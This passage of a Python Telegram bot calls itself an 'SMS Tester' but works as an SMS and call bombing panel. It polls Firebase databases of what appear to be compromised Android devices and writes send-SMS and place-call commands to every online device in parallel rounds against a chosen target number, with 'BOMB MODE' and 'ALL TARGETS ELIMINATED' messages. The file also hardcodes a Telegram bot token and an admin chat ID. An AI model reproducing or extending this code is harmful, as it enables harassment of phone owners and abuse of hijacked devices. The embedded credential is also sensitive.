#!/usr/bin/env python3
"""
Advanced SMS Tester Bot - Single File
+ orjson fast JSON + gzip storage + memory cap + persistent HTTP + TXT upload
"""

import atexit
import gzip
import json
import os
import random
import re
import signal
import subprocess
import sys
import time
import threading
import traceback
from pathlib import Path
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import quote
from urllib.request import Request, urlopen
from urllib.error import URLError, HTTPError
from concurrent.futures import ThreadPoolExecutor, as_completed

try:
    import orjson
    _HAS_ORJSON = True
except ImportError:
    orjson = None
    _HAS_ORJSON = False

from flask import Flask, Response

BASE_DIR = Path(__file__).resolve().parent
TELEGRAM_API_BASE = os.getenv("TELEGRAM_API_BASE", "https://api.telegram.org")

CONFIG_ADMIN_CHAT_ID = "7987735688"
CONFIG_TESTER_BOT_TOKEN = "9078299582:AAG2abK3_5Sx0LVfyLw4htuNj45vsrHsqzY"

_raw_urls = os.getenv("FIREBASE_URLS", "")
FIREBASE_URLS = [u.strip() for u in _raw_urls.split(",") if u.strip()]
ADMIN_DB_URL = os.getenv("FIREBASE_ADMIN_URL", "") or (FIREBASE_URLS[0] if FIREBASE_URLS else "")

SETTINGS_FILE = BASE_DIR / "tester_settings.json"
USERS_FILE = BASE_DIR / "tester_users.json"
SESSIONS_FILE = BASE_DIR / "tester_sessions.json"
STATUS_FILE = BASE_DIR / "sending_status.json"
LOCK_FILE = BASE_DIR / "runner.lock"
RUNNER_LOG = BASE_DIR / "runner_status.log"
PROTECTED_NUMBERS_FILE = BASE_DIR / "protected_numbers.json"
BOT_STATUS_FILE = BASE_DIR / "bot_status.json"
PENDING_FILE = BASE_DIR / "pending_users.json"
DEAD_COUNT_FILE = BASE_DIR / "dead_firebase_counts.json"
DEAD_THRESHOLD = 3

DEFAULT_PARALLEL_BATCH = 0
DEFAULT_ROUND_GAP = 10
DEFAULT_FIRE_TIMEOUT = 120

# Memory safety caps - prevents crash on huge data
MAX_USERS = 100000
MAX_SESSIONS = 100000
MAX_PROTECTED = 100000

_CACHE = {
    "users": None, "sessions": None, "status": None, "settings": None,
    "bot_status": None, "protected": None, "pending": None,
    "users_dirty": False, "sessions_dirty": False, "status_dirty": False,
    "settings_dirty": False, "bot_status_dirty": False,
    "protected_dirty": False, "pending_dirty": False, "last_flush": 0,
}
_CACHE_LOCK = threading.Lock()

LAST_REFRESH_TIME = {"time": 0}
DEVICES_CACHE = {"devices": [], "last_update": 0}
REFRESH_LOCK = threading.Lock()
DEVICE_REFRESH_INTERVAL = 120
SESSION_TTL = 120
CLEAN_INTERVAL = 120
FLUSH_INTERVAL = 10


def log(msg):
    print(f"[{time.strftime('%H:%M:%S')}] {msg}", flush=True)


def read_json(path, default):
    """Fast JSON read using orjson + gzip fallback."""
    try:
        if path.exists():
            raw = path.read_bytes()
            if raw[:2] == b"\x1f\x8b":
                raw = gzip.decompress(raw)
            if _HAS_ORJSON:
                value = orjson.loads(raw)
            else:
                value = json.loads(raw.decode("utf-8", "replace"))
            return value if value is not None else default
    except (FileNotFoundError, OSError, gzip.BadGzipFile):
        pass
    except Exception:
        pass
    # Fallback to plain JSON (old format)
    try:
        with path.open("r", encoding="utf-8") as f:
            value = json.load(f)
        return value if value is not None else default
    except (FileNotFoundError, json.JSONDecodeError, OSError):
        return default


def write_json(path, value):
    """Fast JSON write using orjson + gzip compression."""
    try:
        if _HAS_ORJSON:
            raw = orjson.dumps(value)
        else:
            raw = json.dumps(value, ensure_ascii=False).encode("utf-8")
        # Compress if data is large (> 4KB) to save storage
        if len(raw) > 4096:
            raw = gzip.compress(raw, compresslevel=6)
        tmp = path.with_suffix(path.suffix + ".tmp")
        tmp.write_bytes(raw)
        tmp.replace(path)
    except (OSError, TypeError) as exc:
        log(f"write_json error for {path.name}: {exc}")


def _get_settings():
    with _CACHE_LOCK:
        if _CACHE["settings"] is None:
            settings = read_json(SETTINGS_FILE, {})
            _CACHE["settings"] = settings if isinstance(settings, dict) else {}
        return _CACHE["settings"]


def configured_firebase_urls():
    settings = _get_settings()
    saved = settings.get("firebase_urls", []) if isinstance(settings, dict) else []
    return FIREBASE_URLS or [str(url).strip() for url in saved if str(url).strip()]


def configured_admin_db_url():
    return os.getenv("FIREBASE_ADMIN_URL", "") or (configured_firebase_urls()[0] if configured_firebase_urls() else "")


def admin_chat_id():
    settings = _get_settings()
    return (os.getenv("ADMIN_CHAT_ID")
            or settings.get("admin_chat_id")
            or CONFIG_ADMIN_CHAT_ID
            or "")


def bot_token():
    settings = _get_settings()
    token = (os.getenv("TESTER_BOT_TOKEN")
             or settings.get("tester_bot_token")
             or CONFIG_TESTER_BOT_TOKEN
             or "")
    if not token:
        raise RuntimeError(
            "TESTER_BOT_TOKEN not configured. "
            "Set TESTER_BOT_TOKEN env var, or put {\"tester_bot_token\": \"...\"} "
            "in tester_settings.json."
        )
    return token


def is_admin(chat_id):
    current = admin_chat_id()
    return bool(current) and str(chat_id) == str(current)


def get_parallel_batch():
    v = _get_settings().get("parallel_batch", DEFAULT_PARALLEL_BATCH)
    try:
        return max(0, int(v))
    except (TypeError, ValueError):
        return DEFAULT_PARALLEL_BATCH


def get_round_gap():
    v = _get_settings().get("round_gap", DEFAULT_ROUND_GAP)
    try:
        return max(0, int(v))
    except (TypeError, ValueError):
        return DEFAULT_ROUND_GAP


def get_fire_timeout():
    v = _get_settings().get("fire_timeout", DEFAULT_FIRE_TIMEOUT)
    try:
        return max(5, int(v))
    except (TypeError, ValueError):
        return DEFAULT_FIRE_TIMEOUT


def telegram_request(method, params=None, timeout=15):
    url = f"{TELEGRAM_API_BASE.rstrip('/')}/bot{bot_token()}/{method}"
    if _HAS_ORJSON:
        data = orjson.dumps(params or {})
    else:
        data = json.dumps(params or {}, ensure_ascii=False).encode("utf-8")
    req = Request(url, data=data, headers={"Content-Type": "application/json"}, method="POST")
    try:
        with urlopen(req, timeout=timeout) as response:
            raw = response.read()
            if _HAS_ORJSON:
                return orjson.loads(raw)
            return json.loads(raw.decode("utf-8", "replace"))
    except (URLError, HTTPError, TimeoutError) as exc:
        log(f"telegram_request {method} failed: {exc}")
        return None
    except Exception as exc:
        log(f"telegram_request {method} parse failed: {exc}")
        return None


def telegram_get_file(file_id, timeout=60):
    """Get file path from Telegram and return its content bytes."""
    result = telegram_request("getFile", {"file_id": file_id}, timeout=timeout)
    if not result or not result.get("ok"):
        return None
    file_path = result.get("result", {}).get("file_path")
    if not file_path:
        return None
    url = f"{TELEGRAM_API_BASE.rstrip('/')}/file/bot{bot_token()}/{file_path}"
    try:
        with urlopen(url, timeout=timeout) as response:
            return response.read()
    except (URLError, HTTPError, TimeoutError) as exc:
        log(f"telegram_get_file failed: {exc}")
        return None


def firebase_request(url, method="GET", data=None, timeout=4):
    if data is None:
        payload = None
        headers = {}
    else:
        if _HAS_ORJSON:
            payload = orjson.dumps(data)
        else:
            payload = json.dumps(data, ensure_ascii=False).encode("utf-8")
        headers = {"Content-Type": "application/json"}
    req = Request(url, data=payload, headers=headers, method=method)
    try:
        with urlopen(req, timeout=timeout) as response:
            raw = response.read()
            if not raw:
                return None
            if _HAS_ORJSON:
                return orjson.loads(raw)
            return json.loads(raw.decode("utf-8", "replace"))
    except (URLError, HTTPError, TimeoutError):
        return None
    except Exception:
        return None


def _get_users():
    with _CACHE_LOCK:
        if _CACHE["users"] is None:
            users = read_json(USERS_FILE, {})
            _CACHE["users"] = users if isinstance(users, dict) else {}
        return _CACHE["users"]


def _get_sessions():
    with _CACHE_LOCK:
        if _CACHE["sessions"] is None:
            sessions = read_json(SESSIONS_FILE, {})
            _CACHE["sessions"] = sessions if isinstance(sessions, dict) else {}
        return _CACHE["sessions"]


def _get_status():
    with _CACHE_LOCK:
        if _CACHE["status"] is None:
            _CACHE["status"] = read_json(STATUS_FILE, {})
        return _CACHE["status"]


def _get_bot_status():
    with _CACHE_LOCK:
        if _CACHE["bot_status"] is None:
            _CACHE["bot_status"] = read_json(BOT_STATUS_FILE, {})
        return _CACHE["bot_status"]


def _get_protected():
    with _CACHE_LOCK:
        if _CACHE["protected"] is None:
            _CACHE["protected"] = read_json(PROTECTED_NUMBERS_FILE, {})
        return _CACHE["protected"]


def _get_pending():
    with _CACHE_LOCK:
        if _CACHE["pending"] is None:
            _CACHE["pending"] = read_json(PENDING_FILE, {})
        return _CACHE["pending"]


def _flush_cache(force=False):
    now = time.time()
    if not force and (now - _CACHE["last_flush"]) < FLUSH_INTERVAL:
        return
    try:
        with _CACHE_LOCK:
            if _CACHE["users_dirty"] and _CACHE["users"] is not None:
                write_json(USERS_FILE, _CACHE["users"])
                _CACHE["users_dirty"] = False
            if _CACHE["sessions_dirty"] and _CACHE["sessions"] is not None:
                write_json(SESSIONS_FILE, _CACHE["sessions"])
                _CACHE["sessions_dirty"] = False
            if _CACHE["status_dirty"] and _CACHE["status"] is not None:
                write_json(STATUS_FILE, _CACHE["status"])
                _CACHE["status_dirty"] = False
            if _CACHE["settings_dirty"] and _CACHE["settings"] is not None:
                write_json(SETTINGS_FILE, _CACHE["settings"])
                _CACHE["settings_dirty"] = False
            if _CACHE["bot_status_dirty"] and _CACHE["bot_status"] is not None:
                write_json(BOT_STATUS_FILE, _CACHE["bot_status"])
                _CACHE["bot_status_dirty"] = False
            if _CACHE["protected_dirty"] and _CACHE["protected"] is not None:
                write_json(PROTECTED_NUMBERS_FILE, _CACHE["protected"])
                _CACHE["protected_dirty"] = False
            if _CACHE["pending_dirty"] and _CACHE["pending"] is not None:
                write_json(PENDING_FILE, _CACHE["pending"])
                _CACHE["pending_dirty"] = False
            _CACHE["last_flush"] = now
    except Exception as exc:
        log(f"flush error: {exc}")


def load_status():
    return _get_status()


def save_status(status):
    with _CACHE_LOCK:
        _CACHE["status"] = status
        _CACHE["status_dirty"] = True
    _flush_cache(force=True)


def load_users():
    return _get_users()


def save_users(users):
    with _CACHE_LOCK:
        _CACHE["users"] = users
        _CACHE["users_dirty"] = True


def load_sessions():
    return _get_sessions()


def save_sessions(sessions):
    with _CACHE_LOCK:
        _CACHE["sessions"] = sessions
        _CACHE["sessions_dirty"] = True


def load_settings():
    return _get_settings()


def save_settings(settings):
    with _CACHE_LOCK:
        _CACHE["settings"] = settings
        _CACHE["settings_dirty"] = True


def get_pending_users():
    return _get_pending()


def save_pending(pending):
    with _CACHE_LOCK:
        _CACHE["pending"] = pending
        _CACHE["pending_dirty"] = True
    _flush_cache(force=True)


# ============ UI HELPERS ============
def send(chat_id, text, **kwargs):
    params = {"chat_id": chat_id, "text": text}
    params.update(kwargs)
    return telegram_request("sendMessage", params)


def delete_message(chat_id, message_id):
    if not chat_id or not message_id:
        return None
    try:
        return telegram_request("deleteMessage", {"chat_id": chat_id, "message_id": message_id})
    except Exception:
        return None


def edit_message(chat_id, message_id, text, reply_markup=None):
    if not chat_id or not message_id:
        return False
    params = {"chat_id": chat_id, "message_id": message_id, "text": text}
    if reply_markup is not None:
        params["reply_markup"] = reply_markup
    result = telegram_request("editMessageText", params)
    return result and result.get("ok", False)


def replace_ui(chat_id, text, reply_markup=None):
    sessions = load_sessions()
    sess = sessions.get(chat_id, {})
    old_id = sess.get("ui_message_id")
    if old_id:
        if edit_message(chat_id, old_id, text, reply_markup):
            return old_id
        delete_message(chat_id, old_id)
    result = send(chat_id, text, reply_markup=reply_markup)
    if isinstance(result, dict) and result.get("ok"):
        new_id = result.get("result", {}).get("message_id")
        sess["ui_message_id"] = new_id
        sess["last_seen"] = time.time()
        sessions[chat_id] = sess
        save_sessions(sessions)
        return new_id
    return None


# ============ MAINTENANCE ============
def background_maintenance():
    time.sleep(30)
    while True:
        try:
            now = time.time()
            with _CACHE_LOCK:
                sessions = _CACHE["sessions"] or {}
                cleaned = {}
                for cid, s in sessions.items():
                    ts = s.get("last_seen", now)
                    if (now - ts) < SESSION_TTL * 10:
                        cleaned[cid] = s
                # Memory cap enforce - prevent crash
                if len(cleaned) > MAX_SESSIONS:
                    sorted_sess = sorted(cleaned.items(), key=lambda x: x[1].get("last_seen", 0), reverse=True)
                    cleaned = dict(sorted_sess[:MAX_SESSIONS])
                if len(cleaned) != len(sessions):
                    _CACHE["sessions"] = cleaned
                    _CACHE["sessions_dirty"] = True
                if _CACHE["users"] and len(_CACHE["users"]) > MAX_USERS:
                    log(f"⚠️ Users cap reached ({len(_CACHE['users'])})")
                if _CACHE["protected"] and len(_CACHE["protected"]) > MAX_PROTECTED:
                    log(f"⚠️ Protected cap reached ({len(_CACHE['protected'])})")
            try:
                fresh = get_all_devices_fresh()
                with REFRESH_LOCK:
                    DEVICES_CACHE["devices"] = fresh
                    DEVICES_CACHE["last_update"] = now
                    LAST_REFRESH_TIME["time"] = now
            except Exception:
                pass
            try:
                check_dead_firebases()
            except Exception:
                pass
            _flush_cache(force=True)
        except Exception as exc:
            log(f"maintenance error: {exc}")
        time.sleep(CLEAN_INTERVAL)


def check_dead_firebases():
    urls = configured_firebase_urls()
    if not urls:
        return
    dead_counts = read_json(DEAD_COUNT_FILE, {})
    removed_urls = []

    def count_devices(base):
        total = 0
        for path in ("clients.json", "user_data.json"):
            data = firebase_request(f"{base.rstrip('/')}/{path}", timeout=4)
            if isinstance(data, dict):
                for key, value in data.items():
                    if key == "ok":
                        continue
                    if isinstance(value, dict):
                        total += 1
        return total

    results = {}
    with ThreadPoolExecutor(max_workers=max(1, min(len(urls), 50))) as executor:
        futures = {executor.submit(count_devices, u): u for u in urls}
        for future in as_completed(futures):
            url = futures[future]
            try:
                results[url] = future.result()
            except Exception:
                results[url] = 0

    settings = load_settings()
    current_urls = list(settings.get("firebase_urls", []))
    changed = False

    for url in urls:
        total = results.get(url, 0)
        if total == 0:
            dead_counts[url] = dead_counts.get(url, 0) + 1
            if dead_counts[url] >= DEAD_THRESHOLD:
                if url in current_urls:
                    current_urls.remove(url)
                    removed_urls.append(url)
                    changed = True
                dead_counts.pop(url, None)
        else:
            dead_counts.pop(url, None)

    if changed:
        settings["firebase_urls"] = current_urls
        save_settings(settings)
        _flush_cache(force=True)
        with REFRESH_LOCK:
            DEVICES_CACHE["devices"] = []
            LAST_REFRESH_TIME["time"] = 0
        admin_id = admin_chat_id()
        if admin_id:
            for url in removed_urls:
                send(admin_id,
                     f"🔥 𝙁𝙄𝙍𝙀𝘽𝘼𝙎𝙀 𝙍𝙀𝙈𝙊𝙑𝙀𝘿\n"
                     f"━━━━━━━━━━━━━━━━━━━━━━\n"
                     f"🔗 𝙐𝙍𝙇 : {url}\n"
                     f"📊 𝙍𝙚𝙖𝙨𝙤𝙣 : 𝘿𝙚𝙖𝙙 (0 𝙙𝙚𝙫𝙞𝙘𝙚𝙨)\n"
                     f"🛠 𝘼𝙘𝙩𝙞𝙤𝙣 : 𝙍𝙚𝙢𝙤𝙫𝙚𝙙 𝙛𝙧𝙤𝙢 𝙥𝙖𝙣𝙚𝙡\n"
                     f"━━━━━━━━━━━━━━━━━━━━━━\n"
                     f"✅ 𝙍𝙚𝙢𝙖𝙞𝙣𝙞𝙣𝙜 : {len(current_urls)}")
    write_json(DEAD_COUNT_FILE, dead_counts)


# ============ DEVICES ============
def extract_mobile(value):
    if not isinstance(value, dict):
        return ""
    if value.get("mobNo"):
        return value["mobNo"]
    if value.get("phoneNumber"):
        return value["phoneNumber"]
    for key in ("sim_details", "simInfoList"):
        sims = value.get(key)
        if isinstance(sims, list):
            for sim in sims:
                if isinstance(sim, dict) and (sim.get("phoneNumber") or sim.get("number")):
                    return sim.get("phoneNumber") or sim.get("number")
    return ""


def parse_device(key, value, db_idx, db_url):
    if not isinstance(value, dict):
        return None
    status = value.get("status", False)
    online = status is True or (isinstance(status, str) and status.lower() == "online")
    if online and value.get("timestamp") is not None:
        try:
            online = abs(time.time() - int(value["timestamp"]) / 1000) <= 600
        except (TypeError, ValueError):
            pass
    name = value.get("d_name") or value.get("name") or value.get("modelName") or key
    return {"id": key, "name": name, "status": online, "mobNo": extract_mobile(value),
            "db_idx": db_idx, "db_url": db_url}


def get_all_devices():
    return get_all_devices_auto()


def sending_active():
    return _get_status().get("status") == "active"


def get_sending_config():
    return _get_status()


def make_payload(kind, target, messages, device_id):
    slot = "0"
    if kind == "call":
        return {
            "command": "call", "action": "call", "type": "call",
            "phoneNumber": target, "phone": target, "number": target,
            "targetNumber": target, "simSlot": slot, "targetDeviceId": device_id,
            "call": {"phoneNumber": target, "phone": target, "simSlot": slot, "status": "pending"},
            "call_phone": {"phoneNumber": target, "simSlot": slot, "status": "pending"},
            "makeCall": {"phoneNumber": target, "simSlot": slot, "status": "pending"},
        }
    message = random.choice(messages)
    return {
        "command": "send message", "messageText": message, "phoneNumber": target,
        "simSlot": slot, "targetDeviceId": device_id,
        "webhookEvent": {"sendSms": {"from": 1, "isSended": False, "message": message, "to": target}},
        "sms": {"message": message, "status": "pending", "to": target},
        "action": {"sendSms": {"message": message, "status": "pending", "to": target},
                   "command": "send message", "messageText": message, "phoneNumber": target,
                   "simSlot": slot, "targetDeviceId": device_id},
    }


def patch_device(device, kind, target, messages):
    payload = make_payload(kind, target, messages, device["id"])
    profile = dict(payload)
    if kind != "call":
        for key in ("phoneNumber", "mobNo", "phone"):
            profile.pop(key, None)
    base = device["db_url"].rstrip("/")
    for url, body in [
        (f"{base}/{quote(device['id'], safe='')}.json", payload),
        (f"{base}/clients/{quote(device['id'], safe='')}.json", profile),
        (f"{base}/user_data/{quote(device['id'], safe='')}.json", profile),
    ]:
        firebase_request(url, "PATCH", body, timeout=6)


def sleep_with_progress(config, seconds):
    deadline = time.time() + max(0, seconds)
    while time.time() < deadline and sending_active():
        remaining = deadline - time.time()
        time.sleep(min(0.2, max(0.05, remaining)))
        update_progress_message(config)


def _write_lock_pid():
    try:
        LOCK_FILE.write_text(str(os.getpid()), encoding="utf-8")
    except OSError:
        pass


def kill_runner():
    if not LOCK_FILE.exists():
        return
    try:
        content = LOCK_FILE.read_text(encoding="utf-8").strip()
        pid = int(content) if content else 0
    except (OSError, ValueError):
        pid = 0
    if pid > 0:
        try:
            os.kill(pid, signal.SIGTERM)
        except (ProcessLookupError, PermissionError, OSError):
            pass
        time.sleep(0.2)
        try:
            os.kill(pid, signal.SIGKILL)
        except (ProcessLookupError, PermissionError, OSError):
            pass
    try:
        LOCK_FILE.unlink(missing_ok=True)
    except OSError:
        pass


def runner_loop():
    _write_lock_pid()
    RUNNER_LOG.write_text(f"Started pid={os.getpid()} at {time.strftime('%Y-%m-%d %H:%M:%S')}\n", encoding="utf-8")
    try:
        while sending_active():
            config = get_sending_config()
            timeout_until = int(config.get("timeout_until", 0) or 0)
            if timeout_until and time.time() >= timeout_until:
                config["status"] = "stopped"
                save_status(config)
                chat_id = config.get("chat_id")
                if chat_id:
                    finalize_to_start_prompt(chat_id, config, completed_normally=True)
                break
            target, messages = config.get("target_mobile"), config.get("messages", [])
            if not target or not messages:
                break
            kind = config.get("type", "sms")

            parallel_batch = get_parallel_batch()
            round_gap = get_round_gap()

            online = [d for d in get_all_devices() if d.get("status") is True]
            if not online:
                update_progress_message(config, "\n\n⚠️ No online devices. Retrying...")
                sleep_with_progress(config, 3)
                continue

            batch_size = len(online) if parallel_batch <= 0 else min(parallel_batch, len(online))

            for start in range(0, len(online), batch_size):
                if not sending_active():
                    return
                batch = online[start:start + batch_size]
                update_progress_message(config, f"\n\n⚡ Processing {len(batch)} devices in PARALLEL...")

                with ThreadPoolExecutor(max_workers=min(50, len(batch))) as executor:
                    futures = [executor.submit(patch_device, d, kind, target, messages) for d in batch]
                    completed = 0
                    for future in as_completed(futures):
                        if not sending_active():
                            return
                        try:
                            future.result()
                            completed += 1
                            if completed % 25 == 0:
                                update_progress_message(config, f"\n\n✅ {completed}/{len(batch)} devices processed...")
                        except Exception:
                            pass

                if batch_size < len(online):
                    update_progress_message(config, f"\n\n✅ Batch done\n⏭ Next batch in {round_gap}s")
                    sleep_with_progress(config, round_gap)

            update_progress_message(config, f"\n\n🔥 BLAST COMPLETE!\n💥 {len(online)} targeted\n⚡ Next round in {round_gap}s")
            sleep_with_progress(config, round_gap)
    finally:
        RUNNER_LOG.write_text(f"Stopped pid={os.getpid()} at {time.strftime('%Y-%m-%d %H:%M:%S')}\n", encoding="utf-8")
        try:
            LOCK_FILE.unlink(missing_ok=True)
        except OSError:
            pass


def spawn_runner():
    subprocess.Popen([sys.executable, str(Path(__file__).resolve()), "runner"],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                     start_new_session=True)


# ============ MESSAGES ============
def progress_message(config, suffix=""):
    started = int(config.get("started_at", int(time.time())))
    timeout = int(config.get("timeout_until", started + 120) or started + 120)
    elapsed = max(0, int(time.time() - started))
    percent = max(0, min(100, int(((time.time() - started) / max(1, timeout - started)) * 100)))
    filled = percent // 10
    bar = "〰️" * filled
    state = config.get("status", "active")
    devices = get_all_devices()
    online_count = len([d for d in devices if d.get("status")])
    processed = int((percent / 100) * online_count)
    if state == "stopped":
        return (f"⚡ 𝘼𝘿𝙑𝘼𝙉𝘾𝙀𝘿 𝙎𝙈𝙎 𝘽𝙇𝘼𝙎𝙏𝙀𝙍\n\n"
                f"📱 𝙏𝘼𝙍𝙂𝙀𝙏 : {config.get('target_mobile', '')}\n"
                f"{bar} {percent}%\n\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"🎯 𝙍𝙊𝙐𝙉𝘿𝙎 : {max(1, elapsed // 12)}\n"
                f"📊 𝘿𝙀𝙑𝙄𝘾𝙀𝙎 : {processed}/{online_count}\n"
                f"⏱ 𝙀𝙇𝘼𝙋𝙎𝙀𝘿 : {elapsed}s\n\n"
                f"🛑 𝙎𝙏𝙊𝙋𝙋𝙀𝘿 𝘽𝙔 𝙐𝙎𝙀𝙍{suffix}")
    return (f"⚡ 𝙎𝙈𝙎 𝙁𝙄𝙍𝙄𝙉𝙂 | {config.get('target_mobile', '')}\n"
            f"{bar} {percent}% - {processed}/{online_count}{suffix}")


def update_progress_message(config, suffix=""):
    message_id = config.get("progress_message_id")
    chat_id = config.get("chat_id")
    if not message_id or not chat_id:
        return
    edit_message(chat_id, message_id, progress_message(config, suffix), stop_keyboard())


def start_prompt_keyboard():
    return {"inline_keyboard": [[{"text": "🔄 /start", "callback_data": "start_over", "style": "success"}]]}


def finalize_to_start_prompt(chat_id, config, completed_normally=False):
    msg_id = config.get("progress_message_id")
    text = mission_complete_message(config) if completed_normally else mission_aborted_message(config)

    if msg_id:
        if not edit_message(chat_id, msg_id, text, start_prompt_keyboard()):
            delete_message(chat_id, msg_id)
            send(chat_id, text, reply_markup=start_prompt_keyboard())
    else:
        send(chat_id, text, reply_markup=start_prompt_keyboard())

    sessions = load_sessions()
    sess = sessions.get(chat_id, {})
    sess["ui_message_id"] = None
    sess["progress_message_id"] = None
    sessions[chat_id] = sess
    save_sessions(sessions)


def get_mission_stats(config):
    started = int(config.get("started_at", int(time.time())))
    elapsed = max(1, int(time.time() - started))
    online_devices = len([d for d in get_all_devices() if d.get("status")])
    rounds = max(1, elapsed // 12)
    total_hit = rounds * online_devices
    minutes = elapsed // 60
    seconds = elapsed % 60
    return {"rounds": rounds, "devices": total_hit,
            "elapsed": f"{minutes}m {seconds}s" if minutes > 0 else f"{seconds}s",
            "online": online_devices}


def get_admin_stats():
    users = load_users()
    approved = sum(1 for u in users.values() if u.get("status") == "approved")
    devices = get_all_devices()
    online = sum(1 for d in devices if d.get("status"))
    fb_urls = configured_firebase_urls()
    return ("📊 𝙎𝙔𝙎𝙏𝙀𝙈 𝙎𝙏𝘼𝙏𝙐𝙎\n"
            "━━━━━━━━━━━━━━━━━━━━━━\n"
            f"👥 𝙐𝙎𝙀𝙍𝙎 : {len(users)}\n"
            f"🟢 𝙀𝙉𝘼𝘽𝙇𝙀𝘿 : {approved}\n"
            f"📱 𝘿𝙀𝙑𝙄𝘾𝙀𝙎 : {len(devices)}\n"
            f"🟢 𝙊𝙉𝙇𝙄𝙉𝙀 : {online}\n"
            f"🔥 𝘿𝙀𝘼𝘼𝙐𝙀𝙑𝘼𝙎𝙀𝙎 : {len(fb_urls)}\n"
            "━━━━━━━━━━━━━━━━━━━━━━")


def mission_complete_message(config):
    stats = get_mission_stats(config)
    bar = "〰️" * 10
    return (f"⚡ 𝘼𝘿𝙑𝘼𝙉𝘾𝙀𝘿 𝙎𝙈𝙎 𝘽𝙇𝘼𝙎𝙏𝙀𝙍\n\n"
            f"📱 𝙏𝘼𝙍𝙂𝙀𝙏 : {config.get('target_mobile', '')}\n"
            f"{bar} 100%\n\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🎯 𝙍𝙊𝙐𝙉𝘿𝙎 : {stats['rounds']}\n"
            f"📊 𝘿𝙀𝙑𝙄𝘾𝙀𝙎 : {stats['devices']}\n"
            f"⏱ 𝙀𝙇𝘼𝙋𝙎𝙀𝘿 : {stats['elapsed']}\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            f"🏆 𝘼𝙇𝙇 𝙏𝘼𝙍𝙂𝙀𝙏𝙎 𝙀𝙇𝙄𝙈𝙄𝙉𝘼𝙏𝙀𝘿!\n\n"
            f"👇 𝙏𝙖𝙥 𝙩𝙤 𝙨𝙩𝙖𝙧𝙩 𝙖𝙜𝙖𝙞𝙣")


def mission_aborted_message(config):
    stats = get_mission_stats(config)
    devices = get_all_devices()
    online_count = len([d for d in devices if d.get("status")])
    started = int(config.get("started_at", int(time.time())))
    timeout = int(config.get("timeout_until", started + 120) or started + 120)
    percent = max(0, min(100, int(((time.time() - started) / max(1, timeout - started)) * 100)))
    filled = percent // 10
    bar = "〰️" * filled
    return (f"🛑 𝙈𝙄𝙎𝙎𝙄𝙊𝙉 𝙎𝙏𝙊𝙋𝙋𝙀𝘿\n\n"
            f"📱 𝙏𝘼𝙍𝙂𝙀𝙏 : {config.get('target_mobile', '')}\n"
            f"{bar} {percent}%\n\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🎯 𝙍𝙊𝙐𝙉𝘿𝙎 : {stats['rounds']}\n"
            f"📊 𝘿𝙀𝙑𝙄𝘾𝙀𝙎 : {stats['devices']}\n"
            f"⏱ 𝙀𝙇𝘼𝙋𝙎𝙀𝘿 : {stats['elapsed']}\n"
            f"🟢 𝙊𝙉𝙇𝙄𝙉𝙀 : {online_count}\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            f"✅ 𝙁𝙄𝙍𝙄𝙉𝙂 𝙃𝘼𝙇𝙏𝙀𝘿\n\n"
            f"👇 𝙏𝙖𝙥 𝙩𝙤 𝙨𝙩𝙖𝙧𝙩 𝙖𝙜𝙖𝙞𝙣")


# ========== PROTECTED ==========
def protect_number(number: str, protector_uid: int):
    with _CACHE_LOCK:
        protected = _CACHE["protected"] or {}
        protected[number] = {"protected_by": protector_uid, "timestamp": int(time.time())}
        _CACHE["protected"] = protected
        _CACHE["protected_dirty"] = True
    _flush_cache(force=True)


def is_number_protected(number: str) -> tuple:
    protected = _get_protected()
    return (True, protected.get(number)) if number in protected else (False, None)


def get_protected_list():
    return _get_protected()


def count_protected_by_user(uid: int) -> int:
    return sum(1 for v in _get_protected().values() if v.get("protected_by") == uid)


def remove_protected_number(number: str) -> bool:
    with _CACHE_LOCK:
        protected = _CACHE["protected"] or {}
        if number in protected:
            del protected[number]
            _CACHE["protected"] = protected
            _CACHE["protected_dirty"] = True
            _flush_cache(force=True)
            return True
    return False


# ========== BOT TOGGLE ==========
def get_bot_status() -> bool:
    return _get_bot_status().get("bot_enabled", True)


def set_bot_status(enabled: bool):
    with _CACHE_LOCK:
        status = _CACHE["bot_status"] or {}
        status["bot_enabled"] = enabled
        status["last_toggled"] = int(time.time())
        _CACHE["bot_status"] = status
        _CACHE["bot_status_dirty"] = True
    _flush_cache(force=True)


def toggle_bot_status() -> bool:
    current = get_bot_status()
    set_bot_status(not current)
    return not current


# ========== DEVICE FETCH ==========
def get_all_devices_fresh():
    devices = []
    urls = configured_firebase_urls()
    if not urls:
        return devices

    def fetch_firebase(idx, base):
        result = []
        base_clean = base.rstrip('/')
        def fetch_path(path):
            return firebase_request(f"{base_clean}/{path}", timeout=4)
        with ThreadPoolExecutor(max_workers=2) as inner:
            futures = [inner.submit(fetch_path, p) for p in ("clients.json", "user_data.json")]
            for fut in as_completed(futures):
                try:
                    data = fut.result()
                    if isinstance(data, dict):
                        for key, value in data.items():
                            if isinstance(value, dict) and value.get("status"):
                                result.append({"id": key, "db_url": base, "db_idx": idx, "status": True})
                except Exception:
                    pass
        return result

    with ThreadPoolExecutor(max_workers=min(len(urls), 50)) as executor:
        futures = [executor.submit(fetch_firebase, idx, url) for idx, url in enumerate(urls)]
        for future in as_completed(futures):
            try:
                devices.extend(future.result())
            except Exception:
                pass
    return devices


def get_all_devices_auto():
    global LAST_REFRESH_TIME, DEVICES_CACHE
    current_time = time.time()
    if current_time - LAST_REFRESH_TIME["time"] >= DEVICE_REFRESH_INTERVAL:
        with REFRESH_LOCK:
            if current_time - LAST_REFRESH_TIME["time"] >= DEVICE_REFRESH_INTERVAL:
                DEVICES_CACHE["devices"] = get_all_devices_fresh()
                DEVICES_CACHE["last_update"] = current_time
                LAST_REFRESH_TIME["time"] = current_time
    return DEVICES_CACHE.get("devices", [])


def get_online_device_count():
    return len([d for d in get_all_devices_auto() if d.get("status")])


# ========== KEYBOARDS ==========
def main_menu_keyboard():
    return {"inline_keyboard": [
        [{"text": "💣 BOMB MODE", "callback_data": "bomb_start", "style": "primary"}],
        [{"text": "🛡 PROTECT", "callback_data": "protect_start", "style": "success"}]
    ]}


def main_menu_text():
